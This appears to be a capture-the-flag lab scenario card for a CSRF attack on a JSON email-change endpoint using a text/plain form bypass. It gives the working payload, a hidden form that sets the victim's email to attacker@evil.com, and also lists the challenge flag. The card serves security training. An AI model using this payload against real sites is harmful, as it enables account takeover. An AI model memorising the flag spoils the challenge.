# Scenario 032 — CSRF on JSON endpoint via text/plain bypass

**Port:** 8032 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** CSRF-JSON

Host an HTML page (or just submit one inline) with `<form action=/api/email method=post enctype=text/plain><input name=email value=attacker@evil.com></form>` and report it to /report.

## Flag
`FLAG{ff35a7482f32ace1fdc4b77dd5cd84a5}`
